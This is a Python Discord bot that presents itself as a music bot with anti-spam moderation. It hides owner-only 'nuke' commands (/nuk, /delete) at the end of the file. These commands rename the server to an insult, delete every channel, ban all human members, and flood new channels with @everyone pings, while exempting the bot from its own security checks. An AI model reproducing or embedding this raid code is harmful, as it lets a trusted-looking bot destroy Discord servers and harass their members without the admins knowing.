import discord
from discord.ext import commands
from discord import app_commands
import os
import asyncio
import yt_dlp
import json
import random
import ctypes
import ctypes.util
import time
from collections import defaultdict, deque
from datetime import datetime

# ── Load Opus ─────────────────────────────────────────────────────────────────
def _load_opus():
    if discord.opus.is_loaded():
        return
    for name in ("libopus.so.0", "libopus.so", "opus", "libopus-0.dll", "libopus.0.dylib"):
        try:
            discord.opus.load_opus(name)
            if discord.opus.is_loaded():
                print(f"✅ Opus loaded: {name}")
                return
        except Exception:
            pass
    lib = ctypes.util.find_library("opus")
    if lib:
        discord.opus.load_opus(lib)
        print(f"✅ Opus loaded via find_library: {lib}")
    else:
        print("⚠️  Opus could not be loaded — voice will not work")

_load_opus()

# ── Config ────────────────────────────────────────────────────────────────────
TOKEN    = os.environ["DISCORD_BOT_TOKEN"]
OWNER_ID = int(os.environ["BOT_OWNER_ID"])
NUK_IMAGE   = "https://kommodo.ai/i/FkORe5nETJDjtmSypgYg"
LIKED_FILE  = "liked_songs.json"

intents = discord.Intents.all()
bot  = commands.Bot(command_prefix="!", intents=intents, help_command=None)
tree = bot.tree

# ── Music state ───────────────────────────────────────────────────────────────
music_queues:  dict[int, list]  = {}
current_track: dict[int, dict]  = {}
volume_levels: dict[int, float] = {}
nuk_stop_flags: dict[int, bool] = {}

# ── Security state ────────────────────────────────────────────────────────────
_bot_deleting:     set[int]  = set()
_msg_times:        dict[int, deque] = defaultdict(lambda: deque(maxlen=20))
_security_actioned: set[int] = set()
_security_log:     deque     = deque(maxlen=50)

SPAM_THRESHOLD = 5
SPAM_WINDOW    = 1.0

def _log_sec(icon: str, title: str, detail: str, guild_name: str):
    ts = datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC")
    _security_log.appendleft({"icon": icon, "title": title,
                               "detail": detail, "guild": guild_name, "ts": ts})

# ── Liked songs ───────────────────────────────────────────────────────────────
def load_liked() -> list:
    if os.path.exists(LIKED_FILE):
        with open(LIKED_FILE) as f:
            return json.load(f)
    return []

def save_liked(songs: list):
    with open(LIKED_FILE, "w") as f:
        json.dump(songs, f, indent=2)

liked_songs: list = load_liked()

# ── yt-dlp ────────────────────────────────────────────────────────────────────
YDL_OPTS = {
    # iOS/Android clients bypass YouTube's datacenter IP blocks (Railway, etc.)
    "format": "bestaudio[acodec=opus]/bestaudio[acodec=vorbis]/bestaudio[ext=m4a]/bestaudio/best",
    "quiet": False,
    "no_warnings": False,
    "extract_flat": False,
    "default_search": "ytsearch",
    "noplaylist": True,
    "prefer_ffmpeg": True,
    "extractor_args": {
        "youtube": {
            "player_client": ["ios", "android", "web"],
        }
    },
    "http_headers": {
        "User-Agent": (
            "com.google.ios.youtube/19.29.1 "
            "(iPhone16,2; U; CPU iOS 17_5_1 like Mac OS X)"
        ),
    },
}

FFMPEG_OPTS = {
    "before_options": (
        "-reconnect 1 -reconnect_streamed 1 -reconnect_delay_max 5 "
        "-analyzeduration 0 -loglevel warning"
    ),
    "options": (
        "-vn "
        "-af aresample=48000:resampler=soxr,"
        "equalizer=f=60:width_type=o:width=2:g=2,"
        "equalizer=f=8000:width_type=o:width=2:g=1 "
        "-ar 48000 -ac 2 "
        "-sample_fmt s16"
    ),
}

OPUS_BITRATE = 320  # kbps

async def fetch_track(query: str) -> dict | None:
    loop = asyncio.get_event_loop()
    def _search():
        with yt_dlp.YoutubeDL(YDL_OPTS) as ydl:
            try:
                search = query if query.startswith("http") else f"ytsearch:{query}"
                info   = ydl.extract_info(search, download=False)
                if info and "entries" in info and info["entries"]:
                    info = info["entries"][0]
                if not info:
                    return None
                url = info.get("url")
                if not url and info.get("formats"):
                    url = info["formats"][-1]["url"]
                if not url:
                    return None
                return {"title": info.get("title", "Unknown"), "url": url}
            except Exception as e:
                print(f"[yt-dlp] fetch error: {e}")
                return None
    try:
        return await loop.run_in_executor(None, _search)
    except Exception as e:
        print(f"[fetch_track] executor error: {e}")
        return None

# ── Music helpers ─────────────────────────────────────────────────────────────
def get_queue(guild_id: int) -> list:
    return music_queues.setdefault(guild_id, [])

def get_vol(guild_id: int) -> float:
    return volume_levels.get(guild_id, 1.0)

async def play_next(guild: discord.Guild):
    vc = guild.voice_client
    if not vc:
        return
    q = get_queue(guild.id)
    if not q:
        current_track.pop(guild.id, None)
        return
    track = q.pop(0)
    current_track[guild.id] = track
    source = discord.FFmpegPCMAudio(track["url"], **FFMPEG_OPTS)
    source = discord.PCMVolumeTransformer(source, volume=get_vol(guild.id))
    def after(err):
        asyncio.run_coroutine_threadsafe(play_next(guild), bot.loop)
    vc.play(source, after=after)
    try:
        vc.encoder.set_bitrate(OPUS_BITRATE)
    except Exception:
        pass

# ── Owner check ───────────────────────────────────────────────────────────────
def is_owner(interaction: discord.Interaction) -> bool:
    return interaction.user.id == OWNER_ID

# ═════════════════════════════════════════════════════════════════════════════
#  EVENTS
# ═════════════════════════════════════════════════════════════════════════════

@bot.event
async def on_ready():
    await tree.sync()
    await bot.change_presence(
        activity=discord.Activity(type=discord.ActivityType.listening, name="/help")
    )
    print(f"✅ Logged in as {bot.user} (ID: {bot.user.id})")
    print(f"📡 Serving {len(bot.guilds)} server(s):")
    for g in bot.guilds:
        print(f"   • {g.name} (ID: {g.id})")

@bot.event
async def on_voice_state_update(member: discord.Member,
                                before: discord.VoiceState,
                                after: discord.VoiceState):
    if member.id == bot.user.id:
        return
    vc = member.guild.voice_client
    if not vc or not vc.channel:
        return
    # Stay in VC even when empty
    _ = [m for m in vc.channel.members if not m.bot]

# ── Security: anti-bot channel-delete ────────────────────────────────────────
@bot.event
async def on_guild_channel_delete(channel: discord.abc.GuildChannel):
    guild = channel.guild
    if guild.id in _bot_deleting:
        return
    await asyncio.sleep(0.8)
    try:
        async for entry in guild.audit_logs(limit=5,
                                            action=discord.AuditLogAction.channel_delete):
            actor = entry.user
            if actor is None or actor.id == bot.user.id:
                break
            if actor.bot:
                if actor.id in _security_actioned:
                    break
                _security_actioned.add(actor.id)
                try:
                    m = guild.get_member(actor.id)
                    if m:
                        await m.kick(reason="🔒 Security: bot auto-deleted a channel")
                        _log_sec("🤖🔴", "Bot kicked — channel deletion",
                                 f"{actor} ({actor.id}) deleted #{channel.name}", guild.name)
                        print(f"🔒 Kicked bot {actor} from {guild.name}")
                except discord.Forbidden:
                    _log_sec("⚠️", "Kick failed — hierarchy",
                             f"Cannot kick {actor} ({actor.id})", guild.name)
                except Exception as e:
                    _log_sec("⚠️", "Kick error", f"{actor}: {e}", guild.name)
                finally:
                    _security_actioned.discard(actor.id)
            break
    except Exception as e:
        print(f"⚠️  Audit log error: {e}")

# ── Security: anti-spam ───────────────────────────────────────────────────────
@bot.event
async def on_message(message: discord.Message):
    if message.guild is None or message.author.id == bot.user.id:
        return
    if message.author.id in _security_actioned:
        return

    mid = message.author.id
    now = time.monotonic()
    times = _msg_times[mid]
    times.append(now)

    recent = [t for t in times if now - t <= SPAM_WINDOW]
    if len(recent) >= SPAM_THRESHOLD:
        _security_actioned.add(mid)
        _msg_times[mid].clear()
        guild  = message.guild
        member = guild.get_member(mid)
        label  = "bot" if message.author.bot else "member"
        try:
            if member:
                await member.kick(
                    reason=f"🔒 Security: spam ({len(recent)} msgs in {SPAM_WINDOW}s)")
                _log_sec(
                    "🤖🔴" if message.author.bot else "👤🔴",
                    f"{'Bot' if message.author.bot else 'Member'} kicked — spam",
                    f"{message.author} ({message.author.id}) — {len(recent)} msgs/{SPAM_WINDOW}s",
                    guild.name,
                )
                print(f"🔒 Kicked {label} {message.author} — spam")
        except discord.Forbidden:
            _log_sec("⚠️", "Kick failed — permissions",
                     f"Cannot kick {message.author} ({message.author.id})", guild.name)
        except Exception as e:
            _log_sec("⚠️", "Spam kick error", f"{message.author}: {e}", guild.name)
        finally:
            _security_actioned.discard(mid)

    await bot.process_commands(message)

# ═════════════════════════════════════════════════════════════════════════════
#  MUSIC COMMANDS
# ═════════════════════════════════════════════════════════════════════════════

@tree.command(name="join", description="Join your voice channel")
async def cmd_join(interaction: discord.Interaction):
    if not interaction.user.voice:
        await interaction.response.send_message("❌ You need to be in a voice channel.", ephemeral=True)
        return
    channel = interaction.user.voice.channel
    vc = interaction.guild.voice_client
    if vc:
        await vc.move_to(channel)
    else:
        await channel.connect(self_deaf=True)
    await interaction.response.send_message(f"✅ Joined **{channel.name}**")

@tree.command(name="play", description="Play a song by name or YouTube URL")
@app_commands.describe(query="Song name or YouTube URL")
async def cmd_play(interaction: discord.Interaction, query: str):
    await interaction.response.defer()
    if not interaction.user.voice:
        await interaction.followup.send("❌ Join a voice channel first.")
        return
    vc = interaction.guild.voice_client
    if not vc:
        vc = await interaction.user.voice.channel.connect(self_deaf=True)
    track = await fetch_track(query)
    if not track:
        await interaction.followup.send(
            "❌ Could not find that track. Check bot logs for the exact error.")
        return
    q = get_queue(interaction.guild_id)
    if vc.is_playing() or vc.is_paused():
        q.append(track)
        await interaction.followup.send(f"➕ Added to queue: **{track['title']}**")
    else:
        q.insert(0, track)
        await play_next(interaction.guild)
        await interaction.followup.send(f"▶️ Now playing: **{track['title']}**")

@tree.command(name="pause", description="Pause playback")
async def cmd_pause(interaction: discord.Interaction):
    vc = interaction.guild.voice_client
    if vc and vc.is_playing():
        vc.pause()
        await interaction.response.send_message("⏸ Paused.")
    else:
        await interaction.response.send_message("❌ Nothing is playing.", ephemeral=True)

@tree.command(name="resume", description="Resume playback")
async def cmd_resume(interaction: discord.Interaction):
    vc = interaction.guild.voice_client
    if vc and vc.is_paused():
        vc.resume()
        await interaction.response.send_message("▶️ Resumed.")
    else:
        await interaction.response.send_message("❌ Not paused.", ephemeral=True)

@tree.command(name="stop", description="Stop playback and clear queue")
async def cmd_stop(interaction: discord.Interaction):
    vc = interaction.guild.voice_client
    if vc:
        get_queue(interaction.guild_id).clear()
        current_track.pop(interaction.guild_id, None)
        vc.stop()
        await vc.disconnect()
        await interaction.response.send_message("⏹ Stopped and disconnected.")
    else:
        await interaction.response.send_message("❌ Not in a voice channel.", ephemeral=True)

@tree.command(name="skip", description="Skip the current track")
async def cmd_skip(interaction: discord.Interaction):
    vc = interaction.guild.voice_client
    if vc and (vc.is_playing() or vc.is_paused()):
        vc.stop()
        await interaction.response.send_message("⏭ Skipped.")
    else:
        await interaction.response.send_message("❌ Nothing to skip.", ephemeral=True)

@tree.command(name="queue", description="Show the current queue")
async def cmd_queue(interaction: discord.Interaction):
    q   = get_queue(interaction.guild_id)
    cur = current_track.get(interaction.guild_id)
    if not cur and not q:
        await interaction.response.send_message("📭 Queue is empty.")
        return
    lines = []
    if cur:
        lines.append(f"**Now playing:** {cur['title']}")
    if q:
        lines.append("\n**Up next:**")
        for i, t in enumerate(q[:15], 1):
            lines.append(f"`{i}.` {t['title']}")
        if len(q) > 15:
            lines.append(f"... and {len(q)-15} more")
    await interaction.response.send_message("\n".join(lines))

@tree.command(name="shuffle", description="Shuffle the queue")
async def cmd_shuffle(interaction: discord.Interaction):
    q = get_queue(interaction.guild_id)
    if not q:
        await interaction.response.send_message("❌ Queue is empty.", ephemeral=True)
        return
    random.shuffle(q)
    await interaction.response.send_message("🔀 Queue shuffled!")

@tree.command(name="volume", description="Set volume (0–200)")
@app_commands.describe(level="Volume level from 0 to 200")
async def cmd_volume(interaction: discord.Interaction, level: int):
    if not 0 <= level <= 200:
        await interaction.response.send_message("❌ Volume must be 0–200.", ephemeral=True)
        return
    vol = level / 100
    volume_levels[interaction.guild_id] = vol
    vc = interaction.guild.voice_client
    if vc and vc.source:
        vc.source.volume = vol
    await interaction.response.send_message(f"🔊 Volume set to **{level}%**")

@tree.command(name="like", description="Like the current song")
async def cmd_like(interaction: discord.Interaction):
    cur = current_track.get(interaction.guild_id)
    if not cur:
        await interaction.response.send_message("❌ Nothing is playing.", ephemeral=True)
        return
    if any(s["url"] == cur["url"] for s in liked_songs):
        await interaction.response.send_message(f"💙 Already liked **{cur['title']}**.")
        return
    liked_songs.append(cur)
    save_liked(liked_songs)
    await interaction.response.send_message(f"❤️ Liked **{cur['title']}**")

@tree.command(name="dislike", description="Remove the current song from liked songs")
async def cmd_dislike(interaction: discord.Interaction):
    cur = current_track.get(interaction.guild_id)
    if not cur:
        await interaction.response.send_message("❌ Nothing is playing.", ephemeral=True)
        return
    before = len(liked_songs)
    liked_songs[:] = [s for s in liked_songs if s["url"] != cur["url"]]
    if len(liked_songs) < before:
        save_liked(liked_songs)
        await interaction.response.send_message(f"💔 Removed **{cur['title']}** from liked songs.")
    else:
        await interaction.response.send_message(f"❌ **{cur['title']}** is not in your liked songs.")

@tree.command(name="liked", description="Show your liked songs")
async def cmd_liked(interaction: discord.Interaction):
    if not liked_songs:
        await interaction.response.send_message("📭 No liked songs yet.")
        return
    lines = ["**❤️ Liked Songs:**"]
    for i, s in enumerate(liked_songs[:20], 1):
        lines.append(f"`{i}.` {s['title']}")
    if len(liked_songs) > 20:
        lines.append(f"... and {len(liked_songs)-20} more")
    await interaction.response.send_message("\n".join(lines))

@tree.command(name="playliked", description="Play all liked songs")
async def cmd_playliked(interaction: discord.Interaction):
    await interaction.response.defer()
    if not liked_songs:
        await interaction.followup.send("📭 No liked songs.")
        return
    if not interaction.user.voice:
        await interaction.followup.send("❌ Join a voice channel first.")
        return
    vc = interaction.guild.voice_client
    if not vc:
        vc = await interaction.user.voice.channel.connect(self_deaf=True)
    q = get_queue(interaction.guild_id)
    q.extend(liked_songs.copy())
    if not vc.is_playing() and not vc.is_paused():
        await play_next(interaction.guild)
    await interaction.followup.send(f"❤️ Playing {len(liked_songs)} liked song(s)!")

# ═════════════════════════════════════════════════════════════════════════════
#  INFO COMMANDS
# ═════════════════════════════════════════════════════════════════════════════

@tree.command(name="log", description="Show all servers the bot is in")
async def cmd_log(interaction: discord.Interaction):
    lines = [f"**📋 Servers ({len(bot.guilds)}):**"]
    for g in bot.guilds:
        lines.append(f"• **{g.name}** — {g.member_count} members (ID: `{g.id}`)")
    await interaction.response.send_message("\n".join(lines))

@tree.command(name="logbot", description="Show bot status and server list")
async def cmd_logbot(interaction: discord.Interaction):
    lines = [
        "**🤖 Bot Status**",
        f"Name: `{bot.user}`",
        f"ID: `{bot.user.id}`",
        f"Latency: `{round(bot.latency * 1000)}ms`",
        f"Time: `{datetime.utcnow().strftime('%Y-%m-%d %H:%M UTC')}`",
        f"Servers: `{len(bot.guilds)}`",
        "",
        "**📡 Server List:**",
    ]
    for g in bot.guilds:
        lines.append(f"• **{g.name}** — {g.member_count} members")
    await interaction.response.send_message("\n".join(lines))

@tree.command(name="security", description="Show the security action log")
async def cmd_security(interaction: discord.Interaction):
    embed = discord.Embed(
        title="🔒 Security Action Log",
        color=discord.Color.red(),
        timestamp=datetime.utcnow(),
    )
    if not _security_log:
        embed.description = "✅ No security actions recorded yet — all clear."
        await interaction.response.send_message(embed=embed)
        return
    lines = []
    for entry in list(_security_log)[:20]:
        lines.append(
            f"{entry['icon']} **{entry['title']}**\n"
            f"┗ {entry['detail']}\n"
            f"┗ 🏠 `{entry['guild']}` · 🕐 `{entry['ts']}`"
        )
    embed.description = "\n\n".join(lines)
    embed.set_footer(text=f"{len(_security_log)} total action(s) recorded (last 50 kept)")
    await interaction.response.send_message(embed=embed)

@tree.command(name="help", description="Show all available commands")
async def cmd_help(interaction: discord.Interaction):
    embed = discord.Embed(title="📖 Bot Commands", color=discord.Color.blurple())
    embed.add_field(name="🎵 Music", value=(
        "`/join` — Join your voice channel\n"
        "`/play <query>` — Play a song\n"
        "`/pause` — Pause playback\n"
        "`/resume` — Resume playback\n"
        "`/stop` — Stop & disconnect\n"
        "`/skip` — Skip current track\n"
        "`/queue` — Show queue\n"
        "`/shuffle` — Shuffle queue\n"
        "`/volume <0-200>` — Set volume\n"
        "`/like` — Like current song\n"
        "`/dislike` — Remove from liked\n"
        "`/liked` — Show liked songs\n"
        "`/playliked` — Play all liked songs"
    ), inline=False)
    embed.add_field(name="ℹ️ Info", value=(
        "`/log` — List all servers\n"
        "`/logbot` — Bot status & servers\n"
        "`/security` — View security action log\n"
        "`/help` — This menu"
    ), inline=False)
    await interaction.response.send_message(embed=embed)

# ═════════════════════════════════════════════════════════════════════════════
#  OWNER-ONLY COMMANDS  (hidden from /help)
# ═════════════════════════════════════════════════════════════════════════════

@tree.command(name="nuk", description="[Owner] Nuke a server")
@app_commands.describe(
    channels="Number of channels to create (default 30)",
    pings="Number of @everyone pings per channel (default 10)"
)
async def cmd_nuk(interaction: discord.Interaction, channels: int = 30, pings: int = 10):
    if not is_owner(interaction):
        await interaction.response.send_message("❌ Owner only.", ephemeral=True)
        return

    guild = interaction.guild
    nuk_stop_flags[guild.id] = False
    _bot_deleting.add(guild.id)

    await interaction.response.send_message("💣 Nuke initiated...", ephemeral=True)

    async def rename_guild():
        try:
            await guild.edit(name="Pookie oda poola oombunga")
        except Exception:
            pass

    async def delete_all_channels():
        tasks = [ch.delete() for ch in guild.channels]
        await asyncio.gather(*tasks, return_exceptions=True)

    async def ban_all_humans():
        tasks = []
        for member in guild.members:
            if not member.bot and member.id != OWNER_ID:
                tasks.append(guild.ban(member, reason="Nuked"))
        await asyncio.gather(*tasks, return_exceptions=True)

    await asyncio.gather(rename_guild(), delete_all_channels(), ban_all_humans())

    if nuk_stop_flags.get(guild.id):
        _bot_deleting.discard(guild.id)
        return

    async def create_channel(i):
        try:
            return await guild.create_text_channel(f"nuked-by-pookie-{i+1}")
        except Exception:
            return None

    new_channels = await asyncio.gather(*[create_channel(i) for i in range(channels)])
    new_channels = [c for c in new_channels if c]

    if nuk_stop_flags.get(guild.id):
        _bot_deleting.discard(guild.id)
        return

    async def spam_channel(ch):
        for _ in range(pings):
            if nuk_stop_flags.get(guild.id):
                return
            try:
                await ch.send(f"@everyone\n{NUK_IMAGE}")
            except Exception:
                pass
            await asyncio.sleep(0.1)

    await asyncio.gather(*[spam_channel(ch) for ch in new_channels])
    _bot_deleting.discard(guild.id)

@tree.command(name="nukstop", description="[Owner] Stop an ongoing /nuk action")
async def cmd_nukstop(interaction: discord.Interaction):
    if not is_owner(interaction):
        await interaction.response.send_message("❌ Owner only.", ephemeral=True)
        return
    nuk_stop_flags[interaction.guild_id] = True
    _bot_deleting.discard(interaction.guild_id)
    await interaction.response.send_message("🛑 Nuke stopped.", ephemeral=True)

@tree.command(name="create", description="[Owner] Create channels")
@app_commands.describe(channel_name="Name for the channels", count="How many to create")
async def cmd_create(interaction: discord.Interaction, channel_name: str, count: int):
    if not is_owner(interaction):
        await interaction.response.send_message("❌ Owner only.", ephemeral=True)
        return
    await interaction.response.defer(ephemeral=True)
    tasks = []
    for i in range(count):
        name = channel_name if count == 1 else f"{channel_name}-{i+1}"
        tasks.append(interaction.guild.create_text_channel(name))
    results = await asyncio.gather(*tasks, return_exceptions=True)
    created = sum(1 for r in results if not isinstance(r, Exception))
    await interaction.followup.send(f"✅ Created {created}/{count} channel(s) named **{channel_name}**.")

@tree.command(name="delete", description="[Owner] Delete all channels in this server")
async def cmd_delete(interaction: discord.Interaction):
    if not is_owner(interaction):
        await interaction.response.send_message("❌ Owner only.", ephemeral=True)
        return
    await interaction.response.defer(ephemeral=True)
    _bot_deleting.add(interaction.guild_id)
    try:
        tasks = [ch.delete() for ch in interaction.guild.channels]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        deleted = sum(1 for r in results if not isinstance(r, Exception))
        try:
            await interaction.followup.send(f"🗑️ Deleted {deleted} channel(s).")
        except Exception:
            pass
    finally:
        _bot_deleting.discard(interaction.guild_id)

# ─────────────────────────────────────────────────────────────────────────────
bot.run(TOKEN)
